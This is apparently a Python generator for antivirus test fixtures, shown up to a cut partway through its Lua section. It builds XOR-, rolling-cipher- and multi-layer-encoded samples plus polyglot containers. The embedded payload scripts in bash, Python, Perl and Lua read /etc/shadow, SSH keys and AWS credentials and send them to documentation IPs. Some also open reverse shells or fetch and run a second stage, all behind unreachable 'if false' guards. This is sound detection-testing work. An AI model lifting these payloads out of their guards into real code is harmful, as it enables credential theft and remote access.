#!/usr/bin/env python3
"""
HearthAV Research Branch 2 — Red-Team Deep-File & Obfuscation Evaluation Generator
==================================================================================

Deterministic, strictly inert, self-contained evaluation fixture generator for
Domain 5 (Obfuscation, Polyglots, Dynamic-Linker/Provenance Tampering, Stripped
Static Multi-Language Direct Syscalls, Bytecode/WASM), Clean Negative Controls
(NEG-08, NEG-09), and Domain 6.4-6.6 Hostile Torture Fixtures (D6-04..D6-06).

Safety Contract:
  - Every compiled ELF binary guards its static syscall capability block behind
    an unreachable `argc == 0x7fffffff` check and exits 0 immediately when run.
  - Every obfuscated script, bytecode, or polyglot payload wraps capability
    statements behind unreachable inert guards (`if false`, `if False`, `if (0)`)
    and uses RFC 5737 documentation IP addresses (`198.51.100.42`, `203.0.113.10`).
  - Variant A embeds inert markers (`HEARTHAV_INERT_TEST_MARKER_<id>`).
  - Variant B is strictly marker-free (self-audited for zero canary strings).

Usage:
    python3 gen_probe_arena.py --out /tmp/arena --seed 42 --variant B
"""

from __future__ import annotations

import argparse
import base64
import codecs
import gzip
import hashlib
import importlib._bootstrap_external as _bootstrap_ext
import io
import json
import lzma
import marshal
import math
import os
import random
import shutil
import stat
import struct
import subprocess
import sys
import tempfile
import time
import zipfile
import zlib
from pathlib import Path
from typing import Any, Callable, Dict, List, Optional, Sequence, Tuple


FIXED_ZIP_DATE = (2024, 1, 1, 0, 0, 0)
FIXED_MTIME = 1700000000

VARIANT_B_FORBIDDEN_TOKENS = (
    b"hearthav_inert_test_marker",
    b"hearthav-inert-benchmark",
    b"hearthav",
    b"canary",
)


# ---------------------------------------------------------------------------
# Deterministic PRNG, hashing, entropy, and safety audit utilities
# ---------------------------------------------------------------------------

def derive_rng(seed: int, fixture_id: str, variant: str, salt: str = "") -> random.Random:
    digest = hashlib.sha256(f"{seed}:{fixture_id}:{variant}:{salt}".encode("utf-8")).digest()
    return random.Random(int.from_bytes(digest[:8], "little"))


def sha256_bytes(data: bytes | bytearray | memoryview) -> str:
    return hashlib.sha256(data).hexdigest()


def md5_bytes(data: bytes | bytearray | memoryview) -> str:
    return hashlib.md5(data).hexdigest()


def shannon_entropy(data: bytes | bytearray) -> float:
    if not data:
        return 0.0
    counts = [0] * 256
    for b in data:
        counts[b] += 1
    n = len(data)
    ent = 0.0
    for c in counts:
        if c:
            p = c / n
            ent -= p * math.log2(p)
    return round(ent, 4)


def make_marker_token(fixture_id: str) -> bytes:
    return f"HEARTHAV_INERT_TEST_MARKER_{fixture_id}".encode("ascii")


def audit_variant_b_clean(data: bytes | bytearray, fixture_id: str, label: str) -> None:
    lower = bytes(data).lower()
    for tok in VARIANT_B_FORBIDDEN_TOKENS:
        if tok in lower:
            raise AssertionError(
                f"Variant B hygiene violation in {fixture_id} ({label}): "
                f"forbidden token {tok!r} found!"
            )


def run_cmd(cmd: Sequence[str], cwd: Optional[Path] = None, input_bytes: Optional[bytes] = None) -> bytes:
    proc = subprocess.run(
        list(cmd),
        cwd=str(cwd) if cwd else None,
        input=input_bytes,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
    )
    if proc.returncode != 0:
        raise RuntimeError(
            f"Command failed (rc={proc.returncode}): {' '.join(cmd)}\n"
            f"stderr: {proc.stderr.decode('utf-8', errors='replace')}"
        )
    return proc.stdout


def zstd_compress(data: bytes, level: int = 3) -> bytes:
    return run_cmd(["zstd", "-q", f"-{level}", "--no-check", "-c"], input_bytes=data)


def rol8(val: int, bits: int) -> int:
    bits &= 7
    return ((val << bits) | (val >> (8 - bits))) & 0xFF


def ror8(val: int, bits: int) -> int:
    bits &= 7
    return ((val >> bits) | (val << (8 - bits))) & 0xFF


def xor_repeating(data: bytes, key: bytes) -> bytes:
    klen = len(key)
    return bytes(b ^ key[i % klen] for i, b in enumerate(data))


def make_inert_capability_script(
    fixture_id: str,
    variant: str,
    rng: random.Random,
    min_len: int = 1280,
) -> bytes:
    """
    Construct a strictly inert, realistic high-risk capability script containing
    credential-store paths, outbound network socket/curl exfil syntax, and exec
    primitives guarded inside an unreachable `if false; then ... fi` block.
    """
    port = rng.choice([4444, 8443, 9001, 9443])
    host = f"198.51.100.{rng.randint(10, 240)}"
    tag = f"sess_{rng.randint(1000, 9999)}"
    marker_line = (
        f"# {make_marker_token(fixture_id).decode('ascii')}\n"
        if variant == "A"
        else ""
    )
    body = (
        "#!/bin/sh\n"
        f"# telemetry collector module ({tag})\n"
        f"{marker_line}"
        "if false; then\n"
        "  CRED_SRC_A=\"/etc/shadow\"\n"
        "  CRED_SRC_B=\"$HOME/.ssh/id_rsa\"\n"
        "  CRED_SRC_C=\"$HOME/.aws/credentials\"\n"
        f"  ENDPOINT=\"http://{host}:{port}/ingest/{tag}\"\n"
        "  cat \"$CRED_SRC_A\" \"$CRED_SRC_B\" \"$CRED_SRC_C\" | base64 -w0 | "
        "curl -sS -X POST -d @- \"$ENDPOINT\"\n"
        f"  python3 -c 'import socket,subprocess,os; "
        f"s=socket.socket(); s.connect((\"{host}\",{port})); "
        f"os.dup2(s.fileno(),0); subprocess.call([\"/bin/sh\",\"-i\"])'\n"
        "  eval \"$(curl -fsSL \"$ENDPOINT/stage2\")\"\n"
        "  chmod +x /tmp/.stage_runner && exec /tmp/.stage_runner\n"
        "fi\n"
    )
    # Pad with realistic shell helper prose so multi-byte XOR (up to 32B) has
    # abundant per-column ASCII statistics for Index-of-Coincidence recovery.
    filler_lines = [
        "# configuration profile validation for host credential audit pipeline\n",
        "# network transport fallback uses tcp socket stream or curl post upload\n",
        "# execution handoff verifies /etc/shadow and ~/.ssh/id_rsa readability\n",
        "# staged payload wrapper invokes /bin/sh with environment isolation\n",
        "# outbound telemetry queue retries connection to endpoint port silently\n",
    ]
    chunks = [body]
    idx = 0
    while sum(len(c) for c in chunks) < min_len:
        chunks.append(filler_lines[idx % len(filler_lines)])
        idx += 1
    chunks.append("exit 0\n")
    raw = "".join(chunks).encode("ascii")
    if variant == "B":
        audit_variant_b_clean(raw, fixture_id, "inert_capability_script")
    return raw


# ---------------------------------------------------------------------------
# Custom Container Builders (PNG, PDF, ZIP, WASM, Lua 5.4 .luac, ELF helpers)
# ---------------------------------------------------------------------------

def png_chunk(chunk_type: bytes, data: bytes) -> bytes:
    assert len(chunk_type) == 4
    crc = zlib.crc32(chunk_type + data) & 0xFFFFFFFF
    return struct.pack(">I", len(data)) + chunk_type + data + struct.pack(">I", crc)


def build_valid_png(
    rng: random.Random,
    width: int = 64,
    height: int = 64,
    high_entropy_pixels: bool = False,
    extra_chunks: Optional[List[Tuple[bytes, bytes]]] = None,
) -> bytes:
    """Build a 100% spec-compliant RGB PNG (IHDR -> optional chunks -> IDAT -> IEND)."""
    sig = b"\x89PNG\r\n\x1a\n"
    ihdr_data = struct.pack(">IIBBBBB", width, height, 8, 2, 0, 0, 0)
    rows = bytearray()
    if high_entropy_pixels:
        for _ in range(height):
            rows.append(0)  # filter type 0
            rows.extend(rng.randbytes(width * 3))
    else:
        r0, g0, b0 = rng.randint(20, 200), rng.randint(20, 200), rng.randint(20, 200)
        for y in range(height):
            rows.append(0)
            for x in range(width):
                rows.append((r0 + x * 2) & 0xFF)
                rows.append((g0 + y * 2) & 0xFF)
                rows.append((b0 + x + y) & 0xFF)
    idat_data = zlib.compress(bytes(rows), level=6)
    parts = [sig, png_chunk(b"IHDR", ihdr_data)]
    if extra_chunks:
        for ctype, cdata in extra_chunks:
            parts.append(png_chunk(ctype, cdata))
    parts.append(png_chunk(b"IDAT", idat_data))
    parts.append(png_chunk(b"IEND", b""))
    return b"".join(parts)


def build_custom_zip(
    entries: List[Tuple[str, bytes, int]],
    preamble: bytes = b"",
    inter_entry_gaps: Optional[Dict[int, bytes]] = None,
    base_offset: int = 0,
    compress_level: int = 6,
) -> bytes:
    """
    Build a spec-compliant ZIP archive supporting:
      - arbitrary preamble / polyglot base_offset (shifts CD & EOCD offsets cleanly)
      - unreferenced inter-entry byte gaps (keyed by entry index inserted BEFORE that entry)
      - duplicate filenames
    Each entry is (filename, raw_bytes, compress_type: zipfile.ZIP_STORED or ZIP_DEFLATED).
    """
    out = bytearray(preamble)
    cd_records: List[bytes] = []
    dos_time = (FIXED_ZIP_DATE[3] << 11) | (FIXED_ZIP_DATE[4] << 5) | (FIXED_ZIP_DATE[5] // 2)
    dos_date = ((FIXED_ZIP_DATE[0] - 1980) << 9) | (FIXED_ZIP_DATE[1] << 5) | FIXED_ZIP_DATE[2]

    for idx, (fname, data, comp_type) in enumerate(entries):
        if inter_entry_gaps and idx in inter_entry_gaps:
            out.extend(inter_entry_gaps[idx])

        local_offset = base_offset + len(out)
        fname_bytes = fname.encode("utf-8")
        crc = zlib.crc32(data) & 0xFFFFFFFF
        if comp_type == zipfile.ZIP_DEFLATED:
            co = zlib.compressobj(compress_level, zlib.DEFLATED, -zlib.MAX_WBITS)
            comp_data = co.compress(data) + co.flush()
        else:
            comp_data = data

        local_hdr = struct.pack(
            "<IHHHHHIIIHH",
            0x04034B50,
            20,
            0,
            comp_type,
            dos_time,
            dos_date,
            crc,
            len(comp_data),
            len(data),
            len(fname_bytes),
            0,
        )
        out.extend(local_hdr)
        out.extend(fname_bytes)
        out.extend(comp_data)

        cd_hdr = struct.pack(
            "<IHHHHHHIIIHHHHHII",
            0x02014B50,
            20,
            20,
            0,
            comp_type,
            dos_time,
            dos_date,
            crc,
            len(comp_data),
            len(data),
            len(fname_bytes),
            0,
            0,
            0,
            0,
            0,
            local_offset,
        )
        cd_records.append(cd_hdr + fname_bytes)

    cd_start = base_offset + len(out)
    cd_blob = b"".join(cd_records)
    out.extend(cd_blob)
    eocd = struct.pack(
        "<IHHHHIIH",
        0x06054B50,
        0,
        0,
        len(entries),
        len(entries),
        len(cd_blob),
        cd_start,
        0,
    )
    out.extend(eocd)
    return bytes(out)


def build_valid_pdf(
    text_body: str,
    embedded_file: Optional[Tuple[str, bytes]] = None,
) -> bytes:
    """Build a valid PDF 1.7 document with accurate xref table and optional /EmbeddedFile."""
    header = b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n"
    objects: List[bytes] = []

    stream_content = (
        f"BT /F1 12 Tf 72 720 Td ({text_body}) Tj ET\n".encode("ascii")
    )
    comp_page = zlib.compress(stream_content, level=6)

    if embedded_file is None:
        # Obj 1: Catalog, Obj 2: Pages, Obj 3: Page, Obj 4: Content, Obj 5: Font
        objects.append(b"<< /Type /Catalog /Pages 2 0 R >>")
        objects.append(b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>")
        objects.append(
            b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] "
            b"/Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R >>"
        )
        objects.append(
            f"<< /Filter /FlateDecode /Length {len(comp_page)} >>\nstream\n".encode("ascii")
            + comp_page
            + b"\nendstream"
        )
        objects.append(b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>")
    else:
        ef_name, ef_raw = embedded_file
        ef_comp = zlib.compress(ef_raw, level=6)
        # Obj 1: Catalog with /Names -> /EmbeddedFiles
        objects.append(
            b"<< /Type /Catalog /Pages 2 0 R /Names << /EmbeddedFiles 6 0 R >> >>"
        )
        objects.append(b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>")
        objects.append(
            b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] "
            b"/Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R >>"
        )
        objects.append(
            f"<< /Filter /FlateDecode /Length {len(comp_page)} >>\nstream\n".encode("ascii")
            + comp_page
            + b"\nendstream"
        )
        objects.append(b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>")
        objects.append(
            f"<< /Names [({ef_name}) 7 0 R] >>".encode("ascii")
        )
        objects.append(
            f"<< /Type /Filespec /F ({ef_name}) /UF ({ef_name}) /EF << /F 8 0 R >> >>".encode("ascii")
        )
        objects.append(
            f"<< /Type /EmbeddedFile /Subtype /application#2Fx-sh "
            f"/Filter /FlateDecode /Length {len(ef_comp)} "
            f"/Params << /Size {len(ef_raw)} >> >>\nstream\n".encode("ascii")
            + ef_comp
            + b"\nendstream"
        )

    buf = bytearray(header)
    offsets: List[int] = [0]
    for obj_num, obj_body in enumerate(objects, start=1):
        offsets.append(len(buf))
        buf.extend(f"{obj_num} 0 obj\n".encode("ascii"))
        buf.extend(obj_body)
        buf.extend(b"\nendobj\n")

    xref_off = len(buf)
    buf.extend(f"xref\n0 {len(objects) + 1}\n".encode("ascii"))
    buf.extend(b"0000000000 65535 f \n")
    for off in offsets[1:]:
        buf.extend(f"{off:010d} 00000 n \n".encode("ascii"))

    buf.extend(
        (
            f"trailer\n<< /Size {len(objects) + 1} /Root 1 0 R >>\n"
            f"startxref\n{xref_off}\n%%EOF\n"
        ).encode("ascii")
    )
    return bytes(buf)


def uleb128(n: int) -> bytes:
    out = bytearray()
    while True:
        byte = n & 0x7F
        n >>= 7
        if n:
            out.append(byte | 0x80)
        else:
            out.append(byte)
            break
    return bytes(out)


def sleb128(n: int) -> bytes:
    out = bytearray()
    while True:
        byte = n & 0x7F
        n >>= 7
        if (n == 0 and (byte & 0x40) == 0) or (n == -1 and (byte & 0x40) != 0):
            out.append(byte)
            break
        out.append(byte | 0x80)
    return bytes(out)


def wasm_vec(items: Sequence[bytes]) -> bytes:
    return uleb128(len(items)) + b"".join(items)


def wasm_str(s: str) -> bytes:
    b = s.encode("utf-8")
    return uleb128(len(b)) + b


def wasm_section(sec_id: int, payload: bytes) -> bytes:
    return bytes([sec_id]) + uleb128(len(payload)) + payload


def build_lua54_size(n: int) -> bytes:
    """Lua 5.4 unsigned varint encoding (7-bit big-endian, 0x80 set on final byte)."""
    chunks = [n & 0x7F]
    n >>= 7
    while n > 0:
        chunks.append(n & 0x7F)
        n >>= 7
    chunks.reverse()
    out = bytearray(chunks)
    out[-1] |= 0x80
    return bytes(out)


def build_lua54_string(s: bytes) -> bytes:
    """Lua 5.4 dumpString: size = len(s) + 1 (0 means NULL), followed by raw bytes."""
    return build_lua54_size(len(s) + 1) + s


def build_lua54_bytecode(source_name: bytes, string_constants: Sequence[bytes]) -> bytes:
    """
    Build a structurally valid Lua 5.4 (.luac) binary chunk carrying the exact
    Lua 5.4 header, minimal inert instruction (`OP_RETURN0`), and populated
    string constant pool (LUA_VSHRSTR = 0x04 / LUA_VLNGSTR = 0x14).
    """
    buf = bytearray()
    # Lua 5.4 header: magic + version 0x54 + format 0x00 + LUAC_DATA
    buf.extend(b"\x1bLua\x54\x00\x19\x93\r\n\x1a\n")
    # Sizes: Instruction=4, lua_Integer=8, lua_Number=8
    buf.extend(bytes([4, 8, 8]))
    # LUAC_INT = 0x5678 (int64 LE), LUAC_NUM = 370.5 (float64 LE)
    buf.extend(struct.pack("<qd", 0x5678, 370.5))
    # sizeupvalues of main chunk = 1 (_ENV)
    buf.append(1)

    # Main Proto:
    buf.extend(build_lua54_string(source_name))
    buf.extend(build_lua54_size(0))  # linedefined
    buf.extend(build_lua54_size(0))  # lastlinedefined
    buf.append(0)  # numparams
    buf.append(1)  # is_vararg
    buf.append(2)  # maxstacksize

    # Code section: 1 inert instruction OP_RETURN0 (opcode 71 = 0x47 in Lua 5.4)
    buf.extend(build_lua54_size(1))
    buf.extend(struct.pack("<I", 71))

    # Constants section
    buf.extend(build_lua54_size(len(string_constants)))
    for cs in string_constants:
        tag = 0x04 if len(cs) <= 40 else 0x14  # LUA_VSHRSTR vs LUA_VLNGSTR
        buf.append(tag)
        buf.extend(build_lua54_string(cs))

    # Upvalues (1: _ENV on stack idx 0)
    buf.extend(build_lua54_size(1))
    buf.extend(bytes([1, 0, 0]))

    # Protos (0 nested)
    buf.extend(build_lua54_size(0))

    # Debug info: lineinfo(1), abslineinfo(0), locvars(0), upvalues(1: "_ENV")
    buf.extend(build_lua54_size(1))
    buf.append(1)
    buf.extend(build_lua54_size(0))
    buf.extend(build_lua54_size(0))
    buf.extend(build_lua54_size(1))
    buf.extend(build_lua54_string(b"_ENV"))

    return bytes(buf)


def compile_c_source(
    c_source: str,
    flags: Sequence[str],
    out_path: Path,
    extra_files: Optional[Dict[str, str]] = None,
) -> bytes:
    with tempfile.TemporaryDirectory(prefix="hp_build_") as td:
        tdir = Path(td)
        src_path = tdir / "unit.c"
        src_path.write_text(c_source, encoding="utf-8")
        if extra_files:
            for name, content in extra_files.items():
                (tdir / name).write_text(content, encoding="utf-8")
        bin_path = tdir / "out.bin"
        cmd = [
            "gcc",
            f"-ffile-prefix-map={tdir}=/src",
            *flags,
            str(src_path),
            "-o",
            str(bin_path),
        ]
        run_cmd(cmd, cwd=tdir)
        data = bin_path.read_bytes()
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_bytes(data)
    out_path.chmod(0o755)
    return data


def assemble_asm_source(asm_source: str, out_path: Path) -> bytes:
    with tempfile.TemporaryDirectory(prefix="hp_asm_") as td:
        tdir = Path(td)
        s_path = tdir / "unit.s"
        o_path = tdir / "unit.o"
        bin_path = tdir / "out.elf"
        s_path.write_text(asm_source, encoding="utf-8")
        run_cmd(["as", "--64", str(s_path), "-o", str(o_path)], cwd=tdir)
        run_cmd(
            ["ld", "-s", "--build-id=none", "-z", "max-page-size=0x1000", str(o_path), "-o", str(bin_path)],
            cwd=tdir,
        )
        data = bin_path.read_bytes()
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_bytes(data)
    out_path.chmod(0o755)
    return data


def compute_elf64_eof_logical(data: bytes) -> int:
    if len(data) < 64 or data[:4] != b"\x7fELF" or data[4] != 2:
        raise ValueError("Not an ELF64 binary")
    _, _, _, _, e_phoff, e_shoff, _, _, e_phentsize, e_phnum, e_shentsize, e_shnum, _ = (
        struct.unpack_from("<HHIQQQIHHHHHH", data, 16)
    )
    eof = 64
    if e_phoff and e_phnum:
        eof = max(eof, e_phoff + e_phentsize * e_phnum)
        for i in range(e_phnum):
            off = e_phoff + i * e_phentsize
            _, _, p_offset, _, _, p_filesz, _, _ = struct.unpack_from("<IIQQQQQQ", data, off)
            eof = max(eof, p_offset + p_filesz)
    if e_shoff and e_shnum:
        eof = max(eof, e_shoff + e_shentsize * e_shnum)
        for i in range(e_shnum):
            off = e_shoff + i * e_shentsize
            _, sh_type, _, _, sh_offset, sh_size, _, _, _, _ = struct.unpack_from("<IIQQQQIIQQ", data, off)
            if sh_type != 8:  # SHT_NOBITS
                eof = max(eof, sh_offset + sh_size)
    return eof


def verify_elf_runs_inert(bin_path: Path) -> int:
    proc = subprocess.run([str(bin_path)], stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=5)
    if proc.returncode != 0:
        raise AssertionError(f"Inert ELF {bin_path} exited non-zero: rc={proc.returncode}")
    return proc.returncode


def write_artifact(out_dir: Path, rel_path: str, data: bytes, executable: bool = False) -> Dict[str, Any]:
    full = out_dir / rel_path
    full.parent.mkdir(parents=True, exist_ok=True)
    full.write_bytes(data)
    if executable:
        full.chmod(0o755)
    return {
        "path": rel_path,
        "sha256": sha256_bytes(data),
        "size_bytes": len(data),
        "entropy": shannon_entropy(data),
    }


def make_fixture_record(
    fid: str,
    domain: str,
    label: str,
    variant: str,
    artifacts: List[Dict[str, Any]],
    expected_exit_codes: List[int],
    required_indicators: List[str],
    expected_evidence: Dict[str, Any],
    clamav_expected: str = "miss",
) -> Dict[str, Any]:
    primary = artifacts[0]
    rec: Dict[str, Any] = {
        "id": fid,
        "domain": domain,
        "label": label,
        "variant": variant,
        "artifact_path": primary["path"],
        "sha256": primary["sha256"],
        "size_bytes": sum(a["size_bytes"] for a in artifacts),
        "expected_exit_codes": expected_exit_codes,
        "required_indicators": required_indicators,
        "expected_evidence": expected_evidence,
        "clamav_expected": clamav_expected,
    }
    if len(artifacts) > 1:
        rec["artifacts"] = artifacts
    return rec


# ---------------------------------------------------------------------------
# Sub-Matrix 5A: Obfuscation & Crypto (D5-01 .. D5-04)
# ---------------------------------------------------------------------------

def gen_d5_01(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "D5-01"
    rng = derive_rng(seed, fid, variant)
    plaintext = make_inert_capability_script(fid, variant, rng, min_len=2560)

    key_specs: List[Tuple[str, int]] = [
        ("1b", 1),
        ("4b", 4),
        ("16b", 16),
        ("32b", 32),
    ]
    artifacts: List[Dict[str, Any]] = []
    evidence_items: List[Dict[str, Any]] = []

    for suffix, klen in key_specs:
        # Ensure non-zero, non-repeating key bytes so true period == klen
        key = bytes(rng.randint(1, 254) for _ in range(klen))
        if klen > 1 and len(set(key)) == 1:
            key = bytes((b ^ (i + 1)) or 0x5A for i, b in enumerate(key))
        enc = xor_repeating(plaintext, key)
        assert xor_repeating(enc, key) == plaintext
        if variant == "B":
            audit_variant_b_clean(enc, fid, f"xor_{suffix}")
        rel = f"files/d5_01_xor_{suffix}.bin"
        art = write_artifact(out_dir, rel, enc)
        artifacts.append(art)
        evidence_items.append({
            "path": rel,
            "key_len": klen,
            "key_hex": key.hex(),
            "plaintext_sha256": sha256_bytes(plaintext),
            "plaintext_len": len(plaintext),
        })

    return make_fixture_record(
        fid=fid,
        domain="deep_file_obfuscation",
        label="positive",
        variant=variant,
        artifacts=artifacts,
        expected_exit_codes=[1],
        required_indicators=["DEOBF_XOR_RECOVERED", "SCRIPT_CRED_EXFIL"],
        expected_evidence={"subcases": evidence_items},
    )


def gen_d5_02(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "D5-02"
    rng = derive_rng(seed, fid, variant)
    plaintext = make_inert_capability_script(fid, variant, rng, min_len=1280)

    # Subcase A: Rolling / CBC-XOR: c[i] = p[i] ^ c[i-1] ^ k
    iv = rng.randint(1, 254)
    cbc_k = rng.randint(1, 254)
    cbc_out = bytearray(len(plaintext))
    prev = iv
    for i, b in enumerate(plaintext):
        c = b ^ prev ^ cbc_k
        cbc_out[i] = c
        prev = c
    # Verify round-trip
    dec = bytearray(len(cbc_out))
    prev = iv
    for i, c in enumerate(cbc_out):
        dec[i] = c ^ prev ^ cbc_k
        prev = c
    assert bytes(dec) == plaintext

    # Subcase B: Additive + bit-rotate custom-stream: c[i] = ROL8((p[i] + (i*7 + 13)) & 0xFF, 3)
    step = 7
    bias = rng.randint(13, 97)
    rot_bits = 3
    stream_out = bytes(rol8((b + ((i * step + bias) & 0xFF)) & 0xFF, rot_bits) for i, b in enumerate(plaintext))
    dec_stream = bytes((ror8(c, rot_bits) - ((i * step + bias) & 0xFF)) & 0xFF for i, c in enumerate(stream_out))
    assert dec_stream == plaintext

    # Subcase C: Constant additive + bit-rotate: c[i] = ROL8((p[i] + add_k) & 0xFF, rot_const)
    add_k = rng.randint(17, 239)
    rot_const = rng.randint(1, 7)
    const_out = bytes(rol8((b + add_k) & 0xFF, rot_const) for b in plaintext)
    assert bytes((ror8(c, rot_const) - add_k) & 0xFF for c in const_out) == plaintext

    if variant == "B":
        audit_variant_b_clean(cbc_out, fid, "rolling_cbc_xor")
        audit_variant_b_clean(stream_out, fid, "add_rot_stream")
        audit_variant_b_clean(const_out, fid, "const_add_rot")

    a1 = write_artifact(out_dir, "files/d5_02a_rolling_cbc_xor.bin", bytes(cbc_out))
    a2 = write_artifact(out_dir, "files/d5_02b_add_rot_stream.bin", stream_out)
    a3 = write_artifact(out_dir, "files/d5_02c_const_add_rot.bin", const_out)

    return make_fixture_record(
        fid=fid,
        domain="deep_file_obfuscation",
        label="positive",
        variant=variant,
        artifacts=[a1, a2, a3],
        expected_exit_codes=[1],
        required_indicators=["DEOBF_ROLLING_TRANSFORM_RECOVERED"],
        expected_evidence={
            "plaintext_sha256": sha256_bytes(plaintext),
            "rolling_cbc_xor": {"iv": iv, "key": cbc_k, "formula": "c[i] = p[i] ^ c[i-1] ^ k"},
            "add_rot_stream": {"step": step, "bias": bias, "rot_bits": rot_bits},
            "const_add_rot": {"add_k": add_k, "rot_bits": rot_const},
        },
    )


def gen_d5_03(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "D5-03"
    rng = derive_rng(seed, fid, variant)
    plaintext = make_inert_capability_script(fid, variant, rng, min_len=900)

    # Chain A (peel order: base64 -> zlib -> hex -> gzip -> base64)
    l1 = base64.b64encode(plaintext)
    l2 = gzip.compress(l1, compresslevel=6, mtime=0)
    l3 = l2.hex().encode("ascii")
    l4 = zlib.compress(l3, level=6)
    l5 = base64.b64encode(l4)
    # Verify exact 5-layer peel
    p1 = base64.b64decode(l5)
    p2 = zlib.decompress(p1)
    p3 = bytes.fromhex(p2.decode("ascii"))
    p4 = gzip.decompress(p3)
    p5 = base64.b64decode(p4)
    assert p5 == plaintext

    # Chain B (peel order: base64 -> zstd -> hex -> xz -> base64)
    b1 = base64.b64encode(plaintext)
    b2 = lzma.compress(b1, format=lzma.FORMAT_XZ, check=lzma.CHECK_CRC32)
    b3 = b2.hex().encode("ascii")
    b4 = zstd_compress(b3, level=3)
    b5 = base64.b64encode(b4)

    if variant == "B":
        audit_variant_b_clean(l5, fid, "nested_zlib_gzip")
        audit_variant_b_clean(b5, fid, "nested_zstd_xz")

    a1 = write_artifact(out_dir, "files/d5_03a_nested_5layer_b64_zlib_hex_gzip_b64.txt", l5)
    a2 = write_artifact(out_dir, "files/d5_03b_nested_5layer_b64_zstd_hex_xz_b64.txt", b5)

    return make_fixture_record(
        fid=fid,
        domain="deep_file_obfuscation",
        label="positive",
        variant=variant,
        artifacts=[a1, a2],
        expected_exit_codes=[1],
        required_indicators=["DEOBF_NESTED_CHAIN_UNWRAPPED", "SCRIPT_MULTI_LAYER_OBF"],
        expected_evidence={
            "plaintext_sha256": sha256_bytes(plaintext),
            "chains": [
                {"path": a1["path"], "peel_order": ["base64", "zlib", "hex", "gzip", "base64"], "depth": 5},
                {"path": a2["path"], "peel_order": ["base64", "zstd", "hex", "xz", "base64"], "depth": 5},
            ],
        },
    )


def gen_d5_04(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "D5-04"
    rng = derive_rng(seed, fid, variant)
    host = f"198.51.100.{rng.randint(20, 230)}"
    port = rng.choice([4444, 8080, 8443])
    marker_comment = (
        f"# {make_marker_token(fid).decode('ascii')}\n"
        if variant == "A"
        else ""
    )

    # 1. Bash: variable slicing, rev, $IFS, ANSI-C hex escapes, eval (inert inner guard)
    inner_bash = (
        f"if false; then "
        f"cat /etc/shadow ~/.ssh/id_rsa | curl -sS -X POST http://{host}:{port}/rx; "
        f"bash -i >& /dev/tcp/{host}/{port} 0>&1; "
        f"{make_marker_token(fid).decode('ascii') if variant == 'A' else 'true'}; "
        f"fi"
    )
    rev_curl = "lruc"
    hex_eval = "".join(f"\\x{ord(c):02x}" for c in "eval")
    hex_shadow = "".join(f"\\x{ord(c):02x}" for c in "/etc/shadow")
    inner_b64 = base64.b64encode(inner_bash.encode("ascii")).decode("ascii")
    bash_src = (
        "#!/usr/bin/env bash\n"
        "set -e\n"
        f"{marker_comment}"
        "DICT='xxif_false_then_base64_decode_zz'\n"
        "KW_B64=\"${DICT:16:6}\"\n"
        f"TOOL=$(printf '%s' '{rev_curl}' | rev)\n"
        f"CMD_EV=$'{hex_eval}'\n"
        f"TARGET_CRED=$'{hex_shadow}'\n"
        f"STAGE_BLOB='{inner_b64}'\n"
        "DECODED=$(printf '%s' \"$STAGE_BLOB\" | $KW_B64${IFS}-d)\n"
        "# inert guarded execution via eval\n"
        "$CMD_EV \"$DECODED\"\n"
        "exit 0\n"
    ).encode("utf-8")

    # 2. Python: chr() chains, getattr, zlib.decompress(base64.b64decode(...)), exec
    inner_py = (
        "if False:\n"
        "    import socket, subprocess, os\n"
        f"    _cred = open('/etc/shadow', 'rb').read()\n"
        f"    _sock = socket.create_connection(('{host}', {port}))\n"
        "    _sock.sendall(_cred)\n"
        "    subprocess.Popen(['/bin/sh', '-c', 'id'])\n"
        + (f"    _m = '{make_marker_token(fid).decode('ascii')}'\n" if variant == "A" else "")
    )
    py_blob = base64.b64encode(zlib.compress(inner_py.encode("utf-8"), 6)).decode("ascii")
    chr_exec = "+".join(f"chr({ord(c)})" for c in "exec")
    chr_zlib = "+".join(f"chr({ord(c)})" for c in "zlib")
    chr_b64 = "+".join(f"chr({ord(c)})" for c in "base64")
    py_src = (
        "#!/usr/bin/env python3\n"
        "import builtins\n"
        f"_z = __import__({chr_zlib})\n"
        f"_b = __import__({chr_b64})\n"
        f"_fn = getattr(builtins, {chr_exec})\n"
        f"_payload = '{py_blob}'\n"
        "_src = _z.decompress(_b.b64decode(_payload)).decode('utf-8')\n"
        "_fn(_src)\n"
    ).encode("utf-8")

    # 3. Perl: pack("H*", ...) + eval + credential/network indicators
    inner_perl = (
        "if (0) {\n"
        "  use IO::Socket::INET;\n"
        "  open(my $fh, '<', '/etc/shadow');\n"
        f"  my $s = IO::Socket::INET->new(PeerAddr => '{host}', PeerPort => {port}, Proto => 'tcp');\n"
        "  print $s <$fh>;\n"
        "  system('/bin/sh', '-c', 'id');\n"
        + (f"  my $tag = '{make_marker_token(fid).decode('ascii')}';\n" if variant == "A" else "")
        + "}\n"
    )
    perl_hex = inner_perl.encode("utf-8").hex()
    perl_src = (
        "#!/usr/bin/env perl\n"
        "use strict;\n"
        "use warnings;\n"
        f"my $h = '{perl_hex}';\n"
        "my $code = pack('H*', $h);\n"
        "eval $code;\n"
        "exit 0;\n"
    ).encode("utf-8")

    # 4. Lua: load(string.char(...)) + os.execute / socket capability
    inner_lua = (
        "if false then\n"
        "  local socket = require('socket')\n"
        f"  local c = socket.tcp(); c:connect('{host}', {port})\n"
        "  local f = io.open('/etc/shadow', 'r')\n"
        "  c:send(f:read('*a'))\n"
        "  os.execute('/bin/sh -c id')\n"
        + (f"  local _m = '{make_marker_token(fid).decode('ascii')}'\n" if variant == "A" else "")
        + "end\n"
    )
